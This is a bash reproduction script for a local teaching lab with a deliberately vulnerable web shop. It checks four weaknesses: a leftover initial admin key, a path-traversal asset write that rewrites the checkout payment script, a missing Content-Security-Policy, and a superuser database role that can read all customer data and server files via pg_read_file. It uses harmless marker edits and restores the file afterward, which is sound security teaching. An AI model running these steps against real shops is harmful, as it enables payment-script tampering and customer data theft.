#!/usr/bin/env bash
# Reproduces the four layers of the vulnerable main branch. Run it only against this local lab.
# Exit code 0 = every weakness was reproduced; 1 = something did not behave as expected.
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24380}"
DB_PORT="${LAB_DB_PORT:-24381}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-lab-d187-shop"
INITIAL_KEY="lab-initial-admin-key-0000"
PC_UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"
SP_UA="Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"
NONCE="$(date +%s)$$"
MARK="lab-reproduce-${NONCE}"

TMP_DIR="$(mktemp -d)"
RESTORE_PC=0

fail() {
  echo "FAIL: $*" >&2
  exit 1
}

# put_asset KEY ASSET_PATH CONTENT_FILE OUT_FILE  -> prints the HTTP status
put_asset() {
  if [[ $# -ne 4 ]]; then
    fail "put_asset needs 4 arguments, got $#"
  fi
  python3 - "$2" "$3" > "$TMP_DIR/put_body.json" <<'PY'
import json, pathlib, sys
print(json.dumps({"path": sys.argv[1], "content": pathlib.Path(sys.argv[2]).read_text(encoding="utf-8")}))
PY
  curl -s -o "$4" -w '%{http_code}' -m 5 -X PUT \
    -H "Authorization: Bearer $1" -H "Content-Type: application/json" \
    --data-binary @"$TMP_DIR/put_body.json" "${BASE_URL}/api/admin/assets"
}

# get UA URL_PATH OUT_FILE  -> prints the HTTP status
get() {
  curl -s -o "$3" -w '%{http_code}' -m 5 -A "$1" "${BASE_URL}$2"
}

psql_q() {
  docker compose exec -T db psql -q -t -A -v ON_ERROR_STOP=1 -U postgres -d lab_shop -c "$1"
}

cleanup() {
  if [[ "$RESTORE_PC" -eq 1 ]]; then
    put_asset "$INITIAL_KEY" "pay/checkout-pc.js" "$TMP_DIR/pc_orig.js" /dev/null >/dev/null 2>&1 || true
  fi
  rm -rf "$TMP_DIR"
}
trap cleanup EXIT

echo "=== [0] Waiting for ${BASE_URL}/ready (service ${SERVICE_ID}) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-lab-d187-shop" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)"

echo "=== [1] Layer 1: the initial admin key still works and the asset API writes into the payment script ==="
code="$(get "$PC_UA" /pay/checkout-pc.js "$TMP_DIR/pc_orig.js")"
[[ "$code" == "200" ]] || fail "GET /pay/checkout-pc.js: expected HTTP 200, got ${code}"
code="$(get "$SP_UA" /pay/checkout-sp.js "$TMP_DIR/sp_orig.js")"
[[ "$code" == "200" ]] || fail "GET /pay/checkout-sp.js: expected HTTP 200, got ${code}"
cp "$TMP_DIR/pc_orig.js" "$TMP_DIR/pc_tampered.js"
# Only a marker comment and a variable are added (no code that sends the typed values anywhere).
printf '\n/* %s */ window.__labTampered = "%s";\n' "$MARK" "$NONCE" >> "$TMP_DIR/pc_tampered.js"

code="$(put_asset "$INITIAL_KEY" "content/../pay/checkout-pc.js" "$TMP_DIR/pc_tampered.js" "$TMP_DIR/put1.json")"
[[ "$code" == "200" ]] || fail "PUT content/../pay/checkout-pc.js with the initial admin key: expected HTTP 200, got ${code}"
RESTORE_PC=1
code="$(get "$PC_UA" /pay/checkout-pc.js "$TMP_DIR/pc_now.js")"
[[ "$code" == "200" ]] || fail "GET /pay/checkout-pc.js after the write: expected HTTP 200, got ${code}"
grep -q -- "$MARK" "$TMP_DIR/pc_now.js" || fail "the marker was not found in the served PC payment script"
code="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X PUT -H "Content-Type: application/json" \
  --data-binary @"$TMP_DIR/put_body.json" "${BASE_URL}/api/admin/assets")"
[[ "$code" == "401" ]] || fail "PUT without any key: expected HTTP 401 (the API does check keys), got ${code}"
echo "REPRODUCED [1]: the old initial admin key was accepted, and 'content/../pay/checkout-pc.js' rewrote the PC payment script (a request without a key is 401, so only the old key slips through)."

echo "=== [2] Layer 2: the rewritten script is served as it is, payment goes on, and nothing is recorded ==="
pre_alerts="$(psql_q "SELECT count(*) FROM security_alerts;")"
code="$(get "$PC_UA" /checkout "$TMP_DIR/checkout_pc.html")"
[[ "$code" == "200" ]] || fail "GET /checkout (PC): expected HTTP 200, got ${code}"
grep -q 'src="/pay/checkout-pc.js"' "$TMP_DIR/checkout_pc.html" || fail "PC checkout does not load /pay/checkout-pc.js"
code="$(get "$SP_UA" /checkout "$TMP_DIR/checkout_sp.html")"
[[ "$code" == "200" ]] || fail "GET /checkout (smartphone): expected HTTP 200, got ${code}"
grep -q 'src="/pay/checkout-sp.js"' "$TMP_DIR/checkout_sp.html" || fail "smartphone checkout does not load /pay/checkout-sp.js"
code="$(get "$SP_UA" /pay/checkout-sp.js "$TMP_DIR/sp_now.js")"
[[ "$code" == "200" ]] || fail "GET /pay/checkout-sp.js: expected HTTP 200, got ${code}"
cmp -s "$TMP_DIR/sp_now.js" "$TMP_DIR/sp_orig.js" || fail "the smartphone payment script changed (only the PC script should be rewritten)"
printf '%s' '{"card_name":"TARO YAMADA","card_number":"4111111111111111","exp":"12/30","cvc":"123","amount":3300,"device":"pc"}' > "$TMP_DIR/pay.json"
code="$(curl -s -o "$TMP_DIR/pay_out.json" -w '%{http_code}' -m 5 -X POST -H "Content-Type: application/json" \
  --data-binary @"$TMP_DIR/pay.json" "${BASE_URL}/api/pay")"
[[ "$code" == "200" ]] || fail "POST /api/pay while the script is rewritten: expected HTTP 200, got ${code}"
grep -q '"approved"' "$TMP_DIR/pay_out.json" || fail "payment was not approved"
post_alerts="$(psql_q "SELECT count(*) FROM security_alerts;")"
[[ "$post_alerts" == "$pre_alerts" ]] || fail "expected no new security_alerts rows (pre=${pre_alerts}, post=${post_alerts})"
echo "REPRODUCED [2]: PC visitors get the rewritten script, smartphone visitors get the original (teaching assumption), payment is approved, and security_alerts stays at ${post_alerts}."

echo "=== [3] Layer 3: the payment page sends no Content-Security-Policy ==="
for ua_name in PC SP; do
  if [[ "$ua_name" == "PC" ]]; then ua="$PC_UA"; else ua="$SP_UA"; fi
  code="$(curl -s -D "$TMP_DIR/hdr_${ua_name}.txt" -o /dev/null -w '%{http_code}' -m 5 -A "$ua" "${BASE_URL}/checkout")"
  [[ "$code" == "200" ]] || fail "GET /checkout (${ua_name}) headers: expected HTTP 200, got ${code}"
  if grep -qi '^content-security-policy:' "$TMP_DIR/hdr_${ua_name}.txt"; then
    fail "/checkout (${ua_name}) already sends a Content-Security-Policy header"
  fi
  if grep -qi 'http-equiv="content-security-policy"' "$TMP_DIR/checkout_pc.html" "$TMP_DIR/checkout_sp.html"; then
    fail "/checkout already has a CSP meta tag"
  fi
done
echo "REPRODUCED [3]: /checkout has no CSP, so a rewritten script could send the typed values to any outside host and the browser would not block it."

echo "=== [4] Layer 4: the DB port is published and the app's DB role can take every customer column ==="
published="$(docker compose port db 5432 2>/dev/null || true)"
[[ "$published" =~ :[1-9][0-9]*$ ]] || fail "expected the db port to be published to the host, got '${published}'"
python3 - "$DB_PORT" <<'PY'
import socket, sys
s = socket.socket()
s.settimeout(3)
try:
    s.connect(("127.0.0.1", int(sys.argv[1])))
except OSError as e:
    sys.exit(f"FAIL: could not connect to 127.0.0.1:{sys.argv[1]} ({e})")
finally:
    s.close()
PY
docker compose exec -T shop python3 - <<'PY'
import os, sys
import psycopg

with psycopg.connect(os.environ["DATABASE_URL"]) as conn:
    is_super = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    cur = conn.execute("SELECT * FROM lab_customers")
    cols = [d.name for d in cur.description]
    rows = cur.fetchall()
    host_file = conn.execute("SELECT pg_read_file('/etc/hostname')").fetchone()[0]

need = {"full_name", "address", "phone", "email", "birth_date", "login_id", "password_hash"}
if is_super is not True:
    sys.exit(f"FAIL: expected the app role to be a superuser, got {is_super}")
if not need <= set(cols) or len(rows) < 6:
    sys.exit(f"FAIL: expected >= 6 customers with {sorted(need)}, got {len(rows)} rows / {cols}")
hashes = sum(1 for r in rows if r[cols.index("password_hash")])
print(f"REPRODUCED [4]: the app role is a superuser; it read {len(rows)} customers x {len(cols)} columns "
      f"(incl. {hashes} password hashes) and a server file ({len(host_file.strip())} chars). Values are not printed.")
PY
echo "REPRODUCED [4]: the db port is published at ${published}."

echo "=== [5] Restore the PC payment script ==="
code="$(put_asset "$INITIAL_KEY" "pay/checkout-pc.js" "$TMP_DIR/pc_orig.js" "$TMP_DIR/put2.json")"
[[ "$code" == "200" ]] || fail "restore PUT: expected HTTP 200, got ${code}"
code="$(get "$PC_UA" /pay/checkout-pc.js "$TMP_DIR/pc_restored.js")"
[[ "$code" == "200" ]] && cmp -s "$TMP_DIR/pc_restored.js" "$TMP_DIR/pc_orig.js" || fail "the PC payment script was not restored"
RESTORE_PC=0
echo "restored /pay/checkout-pc.js"

echo "ALL REPRODUCTION CHECKS PASSED"
